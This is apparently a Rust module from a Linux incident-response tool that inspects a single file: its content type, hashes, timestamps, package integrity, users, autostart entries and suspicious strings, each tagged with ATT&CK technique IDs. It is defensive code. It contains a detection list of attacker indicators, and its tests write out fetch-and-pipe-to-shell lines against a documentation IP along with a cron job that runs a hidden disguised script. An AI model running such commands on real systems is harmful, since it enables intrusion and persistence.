// Copyright (c) 2026 TRUValue Information Security
// truvis.thornton@truv.is
// https://truv.is
// SPDX-License-Identifier: MIT

//! Everything about one file, for the question "what is this, and should it be here?": what it really is
//! (by its first bytes, not its name), its checksums, all four times and what they contradict, who may
//! do what with it, the package it belongs to and whether it still is as installed, which processes run
//! or have it open, what starts it, and what is inside: a program's libraries and packed parts, a
//! script's signs, addresses and commands in its text.
//!
//! It only reads, and leaves the access time alone (O_NOATIME). A finding is a reason to look, with the
//! technique it fits; what is ordinary is said to be ordinary.

use std::collections::BTreeSet;
use std::os::unix::fs::{FileTypeExt, MetadataExt};

use serde::Serialize;

use super::elf::{self, Elf};
use super::hash::{self, Sums};
use super::timeline::{stamp, stat_of, Stat};
use crate::distro::Family;
use crate::security::Ctx;
use crate::sys::preload::Level;
use crate::util::{fmt_bytes, sanitize};

/// The most of a file that is hashed.
const HASH_MAX: u64 = 4 << 30;
/// The most of a file whose inside is looked at.
const INSIDE_MAX: usize = 64 << 20;

/// Something worth saying about it.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Note {
    pub level: Level,
    pub what: String,
    /// What follows, and the technique.
    pub why: String,
}

/// The facts.
#[derive(Clone, Debug, Default, Serialize)]
pub struct Facts {
    pub path: String,
    /// What it is by its content.
    pub kind: String,
    pub size: u64,
    pub sums: Option<Sums>,
    /// (which time, local time, seconds).
    pub times: Vec<(String, String, i64)>,
    /// Mode, owner, ACL, capabilities, security label, attributes: (name, value).
    pub rights: Vec<(String, String)>,
    /// The package that installed it, and whether it is as installed.
    pub package: String,
    /// Processes that run it or have it open: (PID, name, how).
    pub used_by: Vec<(i32, String, String)>,
    /// Where it is named so that it starts: (file, line).
    pub started_by: Vec<(String, String)>,
    pub elf: Option<Elf>,
    /// Telling strings from inside: (what kind, the string).
    pub inside: Vec<(String, String)>,
    /// What stands out, worst first.
    pub notes: Vec<Note>,
}

/// What the first bytes say a file is, and whether the name says otherwise.
pub fn magic(b: &[u8]) -> &'static str {
    const M: &[(usize, &[u8], &str)] = &[
        (0, b"\x7fELF", "ELF program or library"),
        (0, b"#!", "script"),
        (0, b"\x1f\x8b", "gzip archive"),
        (0, b"BZh", "bzip2 archive"),
        (0, b"\xfd7zXZ\0", "xz archive"),
        (0, b"\x28\xb5\x2f\xfd", "zstd archive"),
        (0, b"PK\x03\x04", "zip archive (also jar, docx, apk)"),
        (0, b"7z\xbc\xaf\x27\x1c", "7-Zip archive"),
        (0, b"Rar!\x1a\x07", "RAR archive"),
        (257, b"ustar", "tar archive"),
        (0, b"!<arch>\n", "ar archive (a .deb or a static library)"),
        (0, b"\xed\xab\xee\xdb", "RPM package"),
        (0, b"%PDF-", "PDF document"),
        (0, b"\x89PNG\r\n", "PNG image"),
        (0, b"\xff\xd8\xff", "JPEG image"),
        (0, b"GIF8", "GIF image"),
        (0, b"SQLite format 3\0", "SQLite database"),
        (0, b"MZ", "Windows program (PE)"),
        (0, b"\xca\xfe\xba\xbe", "Java class or macOS program"),
        (0, b"-----BEGIN ", "PEM text (a key or a certificate)"),
        (0, b"\xd4\xc3\xb2\xa1", "packet capture"),
        (0, b"\x0a\x0d\x0d\x0a", "packet capture (pcapng)"),
        (0, b"LUKS\xba\xbe", "LUKS encrypted volume"),
        (0, b"\0asm", "WebAssembly"),
        (0, b"LPKSHHRH", "systemd journal"),
    ];
    if b.is_empty() {
        return "empty";
    }
    if let Some((.., what)) = M.iter().find(|(o, m, _)| b.get(*o..o + m.len()) == Some(*m)) {
        return what;
    }
    let head = &b[..b.len().min(4096)];
    if head.contains(&0) || head.iter().filter(|c| **c < 9 || (14..32).contains(*c) && **c != 27).count() * 20 > head.len() { "data" } else { "text" }
}

/// The telling strings in a program or a script: addresses, commands and names that say what it is for,
/// each once. Plain substrings: a reader judges them, not the panel.
pub fn telling(b: &[u8]) -> Vec<(String, String)> {
    // (part of a string, what it says)
    const WORDS: &[(&str, &str)] = &[
        ("/etc/ld.so.preload", "names the file that loads a library into every program (T1574.006)"),
        ("LD_PRELOAD", "names the variable that loads a library first (T1574.006)"),
        ("authorized_keys", "names the file of allowed SSH keys (T1098.004)"),
        ("/etc/shadow", "names the password file (T1003.008)"),
        ("stratum+tcp", "speaks a mining pool's protocol (T1496.001)"),
        ("xmrig", "names a miner (T1496.001)"),
        ("/dev/tcp/", "opens a connection from a shell (T1059.004)"),
        ("HISTFILE", "touches the shell history (T1070.003)"),
        ("/var/log/wtmp", "names the login records (T1070.002)"),
        ("/var/log/lastlog", "names the login records (T1070.002)"),
        ("memfd_create", "can run a program that is never a file (T1620)"),
        ("init_module", "can load a kernel module (T1547.006)"),
        ("/proc/self/exe", "reads or restarts itself"),
        ("process_vm_writev", "can write into other processes (T1055)"),
        ("PTRACE", "can control other processes (T1055.008)"),
        ("crontab", "touches scheduled jobs (T1053.003)"),
        ("/etc/cron", "touches scheduled jobs (T1053.003)"),
        ("systemctl enable", "makes something start at boot (T1543.002)"),
        ("chattr +i", "makes files unchangeable (T1222.002)"),
        ("iptables -F", "empties the firewall (T1685)"),
        ("setenforce 0", "switches SELinux off (T1685)"),
        ("docker.sock", "talks to Docker, which is root on the machine (T1611)"),
        ("169.254.169.254", "asks the cloud's metadata service, which hands out credentials (T1552.005)"),
        (".onion", "an address in the Tor network (T1090.003)"),
        ("base64 -d", "decodes text (T1140)"),
    ];
    let mut out: Vec<(String, String)> = Vec::new();
    let mut seen = BTreeSet::new();
    let printable = |c: &u8| (32..127).contains(c);
    let mut i = 0;
    while i < b.len() && out.len() < 200 {
        if !printable(&b[i]) {
            i += 1;
            continue;
        }
        let n = b[i..].iter().take(2000).take_while(|c| printable(c)).count();
        // SAFETY of the text: printable ASCII only
        let s = std::str::from_utf8(&b[i..i + n]).unwrap_or("");
        i += n;
        if n < 5 {
            continue;
        }
        let shown = |s: &str| crate::util::ellipsize(s.trim(), 140);
        for (w, why) in WORDS {
            if s.contains(w) && seen.insert(w.to_string()) {
                // what stands around the word, not the whole of a linker's merged strings
                let at = s.find(w).unwrap_or(0);
                out.push((why.to_string(), shown(s.get(at.saturating_sub(30)..).unwrap_or(s))));
            }
        }
        for p in ["http://", "https://", "ftp://", "tcp://", "ws://", "wss://"] {
            for (at, _) in s.match_indices(p) {
                let u: String = s[at..].chars().take_while(|c| !c.is_whitespace() && !"\"'<>\\^`{}|".contains(*c)).take(140).collect();
                let host = u[p.len()..].split(['/', ':', '?']).next().unwrap_or("");
                if host.contains('.') && seen.insert(host.to_string()) {
                    out.push(("an address".into(), u));
                }
            }
        }
        for w in s.split(|c: char| !(c.is_ascii_digit() || c == '.' || c == ':')) {
            let ip = w.split(':').next().unwrap_or("");
            if ip.split('.').count() == 4 && ip.parse::<std::net::Ipv4Addr>().is_ok_and(|a| !a.is_unspecified() && !a.is_loopback() && !a.is_broadcast() && a.octets()[0] > 3) && seen.insert(ip.to_string()) {
                out.push(("an IP address (or a version number)".into(), w.trim_matches(':').to_string()));
            }
        }
    }
    out
}

/// What the times say together.
pub fn time_notes(s: &Stat, now: i64, packaged: bool, nanos: (i64, i64)) -> Vec<Note> {
    let mut v = Vec::new();
    let mut add = |level, what: String, why: &str| v.push(Note { level, what, why: why.to_string() });
    if s.mtime > now + 60 {
        add(Level::Review, format!("its content is dated {}, which is in the future", stamp(s.mtime)), "the time was set by hand, or the clock was wrong (T1070.006)");
    }
    if s.btime > 0 && s.btime > s.mtime + 86_400 && !packaged {
        add(Level::Review, format!("the file appeared here on {}, with content dated {}", stamp(s.btime), stamp(s.mtime)), "it was copied or unpacked with its old date, or its date was set back to look old (T1070.006)");
    }
    if nanos.0 == 0 && nanos.1 != 0 && s.ctime > s.mtime && !packaged {
        add(Level::Info, "its modification time has no fraction of a second".into(), "written by a program that sets times (tar, rsync, touch -d), not by saving the file");
    }
    if s.ctime > s.mtime + 86_400 && s.btime < s.ctime - 60 {
        add(Level::Info, format!("its mode, owner, name or times changed on {}, long after its content", stamp(s.ctime)), "ordinary for a file that was moved, or whose rights were changed; the change time can't be set by hand");
    }
    v
}

/// The immutable and append-only flags, where the file system has them (FS_IOC_GETFLAGS).
pub(crate) fn attributes(f: &std::fs::File) -> Option<(bool, bool)> {
    use std::os::fd::AsRawFd;
    let mut flags: libc::c_long = 0;
    // SAFETY: an open file, and a long for the answer, as FS_IOC_GETFLAGS asks.
    let r = unsafe { libc::ioctl(f.as_raw_fd(), libc::FS_IOC_GETFLAGS, &mut flags) };
    (r == 0).then_some((flags & 0x10 != 0, flags & 0x20 != 0))
}

/// Who runs the file, or has it open or mapped: by its device and inode, so another name for it counts and
/// a new file under the old name doesn't.
fn users_of(dev: u64, ino: u64) -> Vec<(i32, String, String)> {
    let same = |p: &str| std::fs::metadata(p).is_ok_and(|m| m.dev() == dev && m.ino() == ino);
    let mut out = Vec::new();
    for pid in crate::sys::proc::pids() {
        let mut how: Vec<&str> = Vec::new();
        if same(&format!("/proc/{pid}/exe")) {
            how.push("runs it");
        }
        // the device in maps is printed as hexadecimal major:minor
        let (maj, min) = (libc::major(dev), libc::minor(dev));
        if how.is_empty() && crate::sys::proc::text(format!("/proc/{pid}/maps")).unwrap_or_default().lines().any(|l| { let mut w = l.split_whitespace().skip(3); w.next().and_then(|d| d.split_once(':')).is_some_and(|(a, b)| u32::from_str_radix(a, 16) == Ok(maj) && u32::from_str_radix(b, 16) == Ok(min)) && w.next().and_then(|i| i.parse().ok()) == Some(ino) }) {
            how.push("has it in memory");
        }
        if std::fs::read_dir(format!("/proc/{pid}/fd")).into_iter().flatten().flatten().any(|e| same(&e.path().to_string_lossy())) {
            how.push("has it open");
        }
        if !how.is_empty() && pid != std::process::id() as i32 {
            out.push((pid, sanitize(&crate::util::read_trim(&format!("/proc/{pid}/comm"))), how.join(", ")));
        }
    }
    out
}

/// The files that start things, or let somebody in, where a path can be named: (file, line).
fn starters(ctx: &Ctx, path: &str) -> Vec<(String, String)> {
    let mut files: Vec<String> = ["/etc/crontab", "/etc/anacrontab", "/etc/rc.local", "/etc/rc.d/rc.local", "/etc/profile", "/etc/bash.bashrc", "/etc/bashrc", "/etc/environment", "/etc/ld.so.preload", "/etc/sudoers", "/etc/inittab"].map(String::from).to_vec();
    for d in [
        "/etc/systemd/system", "/usr/lib/systemd/system", "/run/systemd/system", "/etc/systemd/user", "/usr/lib/systemd/user", "/etc/cron.d", "/etc/cron.hourly", "/etc/cron.daily", "/etc/cron.weekly", "/etc/cron.monthly", "/var/spool/cron", "/var/spool/cron/crontabs", "/etc/profile.d",
        "/etc/udev/rules.d", "/etc/xdg/autostart", "/etc/sudoers.d", "/etc/pam.d", "/etc/init.d", "/etc/modprobe.d", "/etc/logrotate.d", "/etc/update-motd.d", "/etc/NetworkManager/dispatcher.d", "/etc/apt/apt.conf.d", "/etc/polkit-1/rules.d",
    ] {
        for n in ctx.root.list(d) {
            let p = format!("{d}/{n}");
            // drop-in directories hold the ExecStart that counts
            if n.ends_with(".d") {
                files.extend(ctx.root.list(&p).into_iter().map(|x| format!("{p}/{x}")));
            } else {
                files.push(p);
            }
        }
    }
    for h in crate::sys::preload::homes(&ctx.root) {
        files.extend([".bashrc", ".bash_profile", ".profile", ".bash_login", ".zshrc", ".zshenv", ".ssh/rc", ".ssh/authorized_keys", ".bash_logout"].iter().map(|f| format!("{h}/{f}")));
        for d in [".config/systemd/user", ".config/autostart"] {
            files.extend(ctx.root.list(&format!("{h}/{d}")).into_iter().map(|n| format!("{h}/{d}/{n}")));
        }
    }
    let mut out = Vec::new();
    for f in files {
        if f == path {
            out.push((f, "the file itself is in a place whose files are started".into()));
            continue;
        }
        let Some(t) = ctx.root.read_start(&f) else { continue };
        for (i, l) in t.lines().enumerate() {
            let l = l.trim();
            // the whole path, not the start of a longer one
            let named = l.match_indices(path).any(|(at, _)| !l[at + path.len()..].starts_with(|c: char| c.is_alphanumeric() || "._-/".contains(c)) && !l[..at].ends_with(|c: char| c.is_alphanumeric() || "._/".contains(c)));
            if named && !l.starts_with('#') && out.len() < 40 {
                out.push((format!("{f}:{}", i + 1), sanitize(&crate::util::ellipsize(l, 200))));
            }
        }
    }
    out
}

/// The package a file belongs to and what the package manager finds changed about it: (what to show, it is
/// packaged, a note where it differs).
fn package(ctx: &Ctx, path: &str) -> (String, bool, Option<Note>) {
    let first = |o: crate::util::Output| o.ok().then(|| o.out.lines().next().unwrap_or("").trim().to_string()).filter(|l| !l.is_empty());
    let differs = |what: String| Some(Note { level: Level::Alert, what, why: "a program or library that isn't what its package installed was replaced or patched (T1554)".into() });
    match ctx.family {
        Family::Debian => {
            let Some(l) = crate::sys::pkgverify::aliases(path).iter().find_map(|p| first(ctx.cmd(&["dpkg", "-S", "--", p]))) else { return ("none: no package installed it".into(), false, None) };
            let pkg = l.split(": ").next().unwrap_or("").split(',').next().unwrap_or("").trim().to_string();
            let v = ctx.cmd(&["dpkg", "--verify", &pkg]);
            // "??5??????   /usr/bin/x": 5 is the checksum; a c marks a configuration file
            let bad = v.out.lines().find(|l| crate::sys::pkgverify::aliases(path).iter().any(|p| l.ends_with(&format!(" {p}")))).map(str::to_string);
            match bad {
                Some(l) if l.split_whitespace().nth(1) == Some("c") => (format!("{pkg}; a configuration file, changed since"), true, None),
                Some(_) => (format!("{pkg}; its content differs from the package's"), true, differs(format!("its content isn't what the package {pkg} installed"))),
                None => (format!("{pkg}; as installed"), true, None),
            }
        }
        Family::Rhel => {
            let Some(pkg) = first(ctx.cmd(&["rpm", "-qf", "--qf", "%{NAME}\n", "--", path])).filter(|p| !p.contains("not owned")) else { return ("none: no package installed it".into(), false, None) };
            let v = ctx.cmd(&["rpm", "-Vf", "--nodeps", "--noscripts", "--", path]);
            match v.out.lines().find(|l| l.ends_with(&format!(" {path}"))) {
                Some(l) if l.split_whitespace().nth(1) == Some("c") => (format!("{pkg}; a configuration file, changed since"), true, None),
                Some(l) if l.get(..9).is_some_and(|f| f.contains('5')) => (format!("{pkg}; its content differs from the package's"), true, differs(format!("its content isn't what the package {pkg} installed"))),
                Some(l) => (format!("{pkg}; rights or times differ from the package's ({})", l.split_whitespace().next().unwrap_or("")), true, None),
                None => (format!("{pkg}; as installed"), true, None),
            }
        }
        Family::Arch => {
            let Some(pkg) = first(ctx.cmd(&["pacman", "-Qqo", "--", path])) else { return ("none: no package installed it".into(), false, None) };
            let v = ctx.cmd(&["pacman", "-Qkk", &pkg]);
            let bad = v.out.lines().chain(v.err.lines()).any(|l| l.contains(path) && (l.contains("SHA256 checksum mismatch") || l.contains("Size mismatch")));
            if bad { (format!("{pkg}; its content differs from the package's"), true, differs(format!("its content isn't what the package {pkg} installed"))) } else { (format!("{pkg}; as installed"), true, None) }
        }
        Family::Other => ("unknown: this distribution's packages can't be asked".into(), false, None),
    }
}

/// Everything about `path`.
pub fn examine(ctx: &Ctx, path: &str) -> Result<Facts, String> {
    let real = ctx.root.p(path);
    if !path.starts_with('/') {
        return Err("a whole path, please: it starts with /".into());
    }
    // a running program is examined as the kernel has it, whatever became of its file
    let runs = hash::running(&real);
    let m = if runs.is_some() { std::fs::metadata(&real) } else { std::fs::symlink_metadata(&real) }.map_err(|e| crate::util::unreadable(path, &e))?;
    let now = crate::util::now_epoch() as i64;
    let st = stat_of(path.to_string(), &m);
    let mut f = Facts { path: sanitize(path), size: m.len(), ..Default::default() };
    let packaged = if let Some(pid) = runs {
        let was = std::fs::read_link(&real).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        let gone = was.ends_with(" (deleted)");
        let was = was.trim_end_matches(" (deleted)").to_string();
        let owner = ctx.owner(&was);
        f.package = match &owner {
            Some(Some(p)) => format!("{p} installed {}", sanitize(&was)),
            Some(None) => format!("none: no package installed {}", sanitize(&was)),
            None => "there is no package database to ask".into(),
        };
        f.rights = vec![
            ("Runs as".into(), format!("process {pid} ({})", sanitize(&crate::util::read_trim(&format!("/proc/{pid}/comm"))))),
            ("Was at".into(), sanitize(&was)),
            ("Mode".into(), format!("{:04o}, owner {}", m.mode() & 0o7777, m.uid())),
        ];
        if gone {
            f.notes.push(Note { level: Level::Review, what: "it still runs, but its file was deleted".into(), why: "ordinary after an update of its package; otherwise somebody wanted it gone (T1070.004). Copy it from here before the process ends".into() });
        }
        matches!(owner, Some(Some(_)))
    } else {
        let i = crate::sys::fileperm::info(&real.to_string_lossy())?;
        f.kind = i.kind.clone();
        let (pkg, packaged, differs) = package(ctx, path);
        f.package = pkg;
        f.notes.extend(differs);
        f.rights = crate::sys::fileperm::describe(&i);
        f.notes.extend(crate::sys::fileperm::mode_notes(&i, i.mode).into_iter().map(|what| Note { level: if packaged { Level::Info } else { Level::Review }, what, why: String::new() }));
        packaged
    };
    for (n, t, what) in [("Created", st.btime, "born on this file system"), ("Content", st.mtime, "last written; can be set by hand"), ("Metadata", st.ctime, "mode, owner, name or times changed; can't be set by hand"), ("Read", st.atime, "last read, as far as the mount options let it be noted")] {
        f.times.push((format!("{n}: {what}"), if t > 0 { stamp(t) } else { "not kept here".into() }, t));
    }
    f.notes.extend(time_notes(&st, now, packaged, (m.mtime_nsec(), m.ctime_nsec())));

    let t = m.file_type();
    if t.is_file() {
        let h = hash::open_quietly(&real).map_err(|e| crate::util::unreadable(path, &e))?;
        if let Some((immutable, append)) = attributes(&h) {
            if immutable || append {
                f.rights.push(("Attributes".into(), if immutable { "immutable (chattr +i): not even root can change it before that is taken off" } else { "append only (chattr +a)" }.into()));
                f.notes.push(Note { level: Level::Review, what: if immutable { "it is marked immutable" } else { "it is marked append only" }.into(), why: "administrators protect files this way, and intruders theirs against being removed (T1222.002)".into() });
            }
        }
        let mut data: Vec<u8> = Vec::new();
        let mut h = h;
        f.sums = Some(hash::sums(&mut h, HASH_MAX, |b| { let n = b.len().min(INSIDE_MAX.saturating_sub(data.len())); data.extend_from_slice(&b[..n]); Ok(()) }).map_err(|e| crate::util::unreadable(path, &e))?);
        look_inside(&mut f, &data, packaged, m.mode());
        f.used_by = users_of(m.dev(), m.ino());
        if f.used_by.iter().any(|u| u.2.contains("runs it")) && !packaged && ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|d| path.starts_with(d)) {
            f.notes.push(Note { level: Level::Alert, what: "a program that runs from a temporary directory".into(), why: "installed software doesn't live there (T1059, T1036.005)".into() });
        }
    } else if t.is_symlink() {
        let to = std::fs::read_link(&real).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        f.notes.push(Note { level: Level::Info, what: format!("a link to {}", sanitize(&to)), why: "examine that file for its content".into() });
    } else if t.is_char_device() || t.is_block_device() {
        if !path.starts_with("/dev/") {
            f.notes.push(Note { level: Level::Review, what: "a device file outside /dev".into(), why: "a way around the rights on the real one, or a hiding place (T1564)".into() });
        }
    }
    let temporary = ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|d| path.starts_with(d));
    let name = path.rsplit('/').next().unwrap_or("");
    if !name.is_ascii() || name.ends_with(' ') || name.starts_with(' ') || name.chars().any(char::is_control) {
        f.notes.push(Note { level: Level::Review, what: format!("its name has unusual characters: {name:?}"), why: "a name made to be overlooked or mistaken for another (T1036.006)".into() });
    }
    if name.starts_with('.') && ["/tmp/", "/var/tmp/", "/dev/", "/usr/", "/bin/", "/lib", "/etc/"].iter().any(|d| path.starts_with(d)) && !packaged {
        f.notes.push(Note { level: Level::Review, what: if temporary { "a hidden name in a temporary directory" } else { "a hidden name in a system directory" }.into(), why: "ls doesn't show it (T1564.001)".into() });
    }
    f.started_by = starters(ctx, path);
    if temporary && let Some((by, _)) = f.started_by.first() {
        f.notes.push(Note { level: Level::Alert, what: format!("{by} starts it from a temporary directory"), why: "nothing that belongs to the system lives there, and anybody can write there (T1053, T1543)".into() });
    }
    f.notes.sort_by_key(|n| n.level);
    Ok(f)
}

/// The inside of a file: what it is, a program's facts, a script's signs, telling strings.
fn look_inside(f: &mut Facts, data: &[u8], packaged: bool, mode: u32) {
    let kind = magic(data);
    let ext = f.path.rsplit('/').next().unwrap_or("").rsplit_once('.').map_or("", |(_, e)| e).to_ascii_lowercase();
    f.kind = kind.to_string();
    let program = kind.starts_with("ELF");
    // a program that calls itself a picture or a text
    if (program || kind == "script" || kind.starts_with("Windows")) && matches!(ext.as_str(), "jpg" | "jpeg" | "png" | "gif" | "txt" | "log" | "pdf" | "doc" | "conf" | "css" | "ico" | "svg" | "mp3" | "mp4") {
        f.notes.push(Note { level: Level::Alert, what: format!("it is called .{ext}, but it is a {kind}"), why: "a program under a harmless name (T1036.008)".into() });
    }
    if let Some(e) = elf::parse(data) {
        f.kind = e.kind.clone();
        if e.made_with.contains(&"UPX") {
            f.notes.push(Note { level: if packaged { Level::Info } else { Level::Review }, what: "packed with UPX".into(), why: "it unpacks itself when it runs, so its content can't be read here; `upx -d` on a copy unpacks it (T1027.002)".into() });
        } else if e.no_sections {
            f.notes.push(Note { level: Level::Review, what: "it has no section table".into(), why: "every linker writes one: it was taken out, by a packer or against analysis (T1027.002)".into() });
        } else if e.sections.iter().any(|s| s.name == ".text" && s.size > 4096 && s.entropy > 7.4) {
            f.notes.push(Note { level: Level::Review, what: "its code looks compressed or encrypted".into(), why: "machine code has an entropy near 6 bits per byte, this has more than 7.4 (T1027.002)".into() });
        }
        for r in &e.runpath {
            if ["/tmp", "/var/tmp", "/dev/shm", "/home"].iter().any(|d| r.starts_with(d)) || r == "." || r.is_empty() {
                f.notes.push(Note { level: Level::Review, what: format!("it looks for its libraries in {r} first"), why: "whoever can write there can put code into it (T1574.006)".into() });
            }
        }
        if e.appended > 4096 && !packaged {
            f.notes.push(Note { level: Level::Review, what: format!("{} follow the end of the program", fmt_bytes(e.appended)), why: "installers and AppImages carry their files this way; so does hidden data (T1027.009)".into() });
        }
        if e.interpreter.is_empty() && e.kind.contains("program") && !packaged && !e.made_with.contains(&"Go") {
            f.notes.push(Note { level: Level::Info, what: "statically linked".into(), why: "it brings its libraries along and runs on any system; ordinary for Go, Rust and busybox, and usual for malware".into() });
        }
        f.elf = Some(e);
    } else if kind == "script" || kind == "text" && mode & 0o111 != 0 {
        let text = String::from_utf8_lossy(data);
        for s in crate::security::script::judge(&text, true) {
            f.notes.push(Note { level: if s.sure { Level::Alert } else { Level::Review }, what: format!("line {}: {}", s.line, s.what), why: "T1059".into() });
        }
    }
    if program || matches!(kind, "script" | "text" | "data") {
        f.inside = telling(data);
    }
    if !packaged && program && mode & 0o6000 != 0 {
        f.notes.push(Note { level: Level::Alert, what: "a setuid or setgid program that no package installed".into(), why: "whoever runs it gets its owner's rights: a common way to come back as root (T1548.001)".into() });
    }
}

/// A file worth examining, and why.
#[derive(Clone, Debug, PartialEq, Serialize)]
pub struct Candidate {
    pub path: String,
    pub why: String,
    pub level: Level,
    pub size: u64,
    /// When its content or rights last changed (its change time can't be set).
    pub changed: i64,
}

/// Files that deserve a look by where they are and what they are: programs in temporary directories,
/// hidden ones where nothing hides, and programs whose file is gone.
pub fn candidates(ctx: &Ctx) -> Vec<Candidate> {
    let mut v: std::collections::BTreeMap<String, Candidate> = std::collections::BTreeMap::new();
    let mut add = |path: String, why: &str, level, size, changed| {
        v.entry(path.clone()).or_insert(Candidate { path, why: why.into(), level, size, changed });
    };
    for pid in crate::sys::proc::pids() {
        let exe = std::fs::read_link(format!("/proc/{pid}/exe")).map(|p| p.to_string_lossy().into_owned()).unwrap_or_default();
        if exe.ends_with(" (deleted)") {
            let m = std::fs::metadata(format!("/proc/{pid}/exe")).ok();
            add(format!("/proc/{pid}/exe"), &format!("runs, but its file was deleted: {} (T1070.004; ordinary after an update)", sanitize(exe.trim_end_matches(" (deleted)"))), Level::Review, m.as_ref().map_or(0, |m| m.len()), m.as_ref().map_or(0, std::os::unix::fs::MetadataExt::mtime));
        }
    }
    let week = crate::util::now_epoch() as i64 - 7 * 86_400;
    let (files, _) = super::timeline::walk(&ctx.root);
    // whether a package installed it; None: this system can't tell, and nothing is said about packages
    let owned = |p: &str| ctx.owner(p).map(|o| o.is_some());
    for f in files.iter().filter(|f| f.mode & libc::S_IFMT == libc::S_IFREG) {
        let name = f.path.rsplit('/').next().unwrap_or("");
        let exec = f.mode & 0o111 != 0;
        let alone = || owned(&f.path) == Some(false);
        let bin = ["/usr/bin/", "/usr/sbin/", "/bin/", "/sbin/", "/usr/lib/systemd/", "/usr/lib/security/"].iter().any(|d| f.path.starts_with(d));
        if exec && ["/tmp/", "/var/tmp/", "/dev/shm/"].iter().any(|d| f.path.starts_with(d)) {
            add(sanitize(&f.path), "a program in a temporary directory (T1059)", Level::Review, f.size, f.ctime);
        } else if f.mode & 0o6000 != 0 && exec && alone() {
            add(sanitize(&f.path), "runs with its owner's rights, and no package installed it (T1548.001)", Level::Alert, f.size, f.ctime);
        } else if bin && alone() {
            add(sanitize(&f.path), if f.ctime > week { "among the system's programs, from no package, and new this week (T1036.005)" } else { "among the system's programs, but from no package" }, if f.ctime > week { Level::Review } else { Level::Info }, f.size, f.ctime);
        } else if name.starts_with('.') && bin {
            add(sanitize(&f.path), "a hidden file among the system's programs (T1564.001)", Level::Alert, f.size, f.ctime);
        } else if f.path == "/etc/ld.so.preload" {
            add(f.path.clone(), "loads a library into every program (T1574.006)", Level::Alert, f.size, f.ctime);
        }
    }
    let mut v: Vec<Candidate> = v.into_values().collect();
    v.sort_by(|a, b| a.level.cmp(&b.level).then(b.changed.cmp(&a.changed)));
    v.truncate(2000);
    v
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::fsys::Root;

    #[test]
    fn content_says_what_a_file_is() {
        for (b, w) in [(&b"\x7fELF\x02"[..], "ELF program or library"), (b"#!/bin/sh\n", "script"), (b"hello\nworld\n", "text"), (b"", "empty"), (b"\0\x01\x02", "data"), (b"PK\x03\x04", "zip archive (also jar, docx, apk)"), ("grün\n".as_bytes(), "text")] {
            assert_eq!(magic(b), w);
        }
        let mut tar = vec![b'a'; 512];
        tar[257..262].copy_from_slice(b"ustar");
        assert_eq!(magic(&tar), "tar archive");
    }

    #[test]
    fn strings_that_tell() {
        let b = b"\0\0curl -s http://203.0.113.9:8080/x.sh | sh\0\0GLIBC_2.2.5\0/etc/ld.so.preload\0http://203.0.113.9:8080/y\0127.0.0.1\0stratum+tcp://pool.example:3333\x01";
        let t = telling(b);
        let has = |w: &str, s: &str| t.iter().any(|(a, b)| a.contains(w) && b.contains(s));
        assert!(has("an address", "http://203.0.113.9:8080/x.sh") && has("T1574.006", "/etc/ld.so.preload") && has("T1496.001", "stratum+tcp"), "{t:?}");
        assert_eq!(t.iter().filter(|(w, _)| w == "an address").count(), 2, "one line for one host: {t:?}");
        assert!(!t.iter().any(|(_, s)| s.contains("127.0.0.1")));
        assert!(telling(&[b'a'; 100_000]).is_empty());
    }

    #[test]
    fn times_that_contradict_each_other() {
        let s = |m, c, b| Stat { path: "/x".into(), inode: 1, mode: 0, uid: 0, gid: 0, size: 0, atime: 0, mtime: m, ctime: c, btime: b };
        let n = |s: Stat, p, ns| time_notes(&s, 10_000_000, p, ns).into_iter().map(|n| (n.level, n.why)).collect::<Vec<_>>();
        assert!(n(s(100, 100, 100), false, (5, 5)).is_empty());
        let old = n(s(100, 9_000_000, 9_000_000), false, (0, 7));
        assert!(old.iter().any(|(l, w)| *l == Level::Review && w.contains("T1070.006")), "{old:?}");
        assert!(old.iter().any(|(l, w)| *l == Level::Info && w.contains("touch -d")));
        assert!(!n(s(100, 9_000_000, 9_000_000), true, (0, 7)).iter().any(|(l, _)| *l == Level::Review), "a package's files keep their dates");
        assert!(n(s(99_000_000, 1, 1), false, (1, 1)).iter().any(|(_, w)| w.contains("clock was wrong")));
    }

    #[test]
    fn a_file_is_examined() {
        let root = Root(std::env::temp_dir().join(format!("ctrlpanel-examine-{}", std::process::id())));
        let _ = std::fs::remove_dir_all(&root.0);
        let put = |p: &str, b: &[u8]| {
            std::fs::create_dir_all(root.p(p).parent().unwrap()).unwrap();
            std::fs::write(root.p(p), b).unwrap();
        };
        put("/tmp/.x.jpg", b"#!/bin/sh\ncurl http://203.0.113.9/a | sh\n");
        put("/etc/cron.d/job", b"# /tmp/.x.jpg\n* * * * * root /tmp/.x.jpg\n* * * * * root /tmp/.x.jpg2\n");
        let ctx = Ctx::fake(root.clone(), Family::Debian, &[]);
        let f = examine(&ctx, "/tmp/.x.jpg").unwrap();
        let _ = std::fs::remove_dir_all(&root.0);
        assert_eq!((f.kind.as_str(), f.size), ("script", 41));
        assert_eq!(f.sums.as_ref().unwrap().bytes, 41);
        assert_eq!(f.started_by, [("/etc/cron.d/job:2".to_string(), "* * * * * root /tmp/.x.jpg".to_string())], "its whole name only, not in a comment");
        let why: String = f.notes.iter().map(|n| format!("{} {}\n", n.what, n.why)).collect();
        assert!(why.contains("T1036.008") && why.contains("T1564.001") && why.contains("downloads something"), "{why}");
        assert!(f.notes.is_sorted_by_key(|n| n.level) && f.package.starts_with("none"));
        assert!(examine(&ctx, "x").is_err() && examine(&ctx, "/nothing").is_err());
    }
}
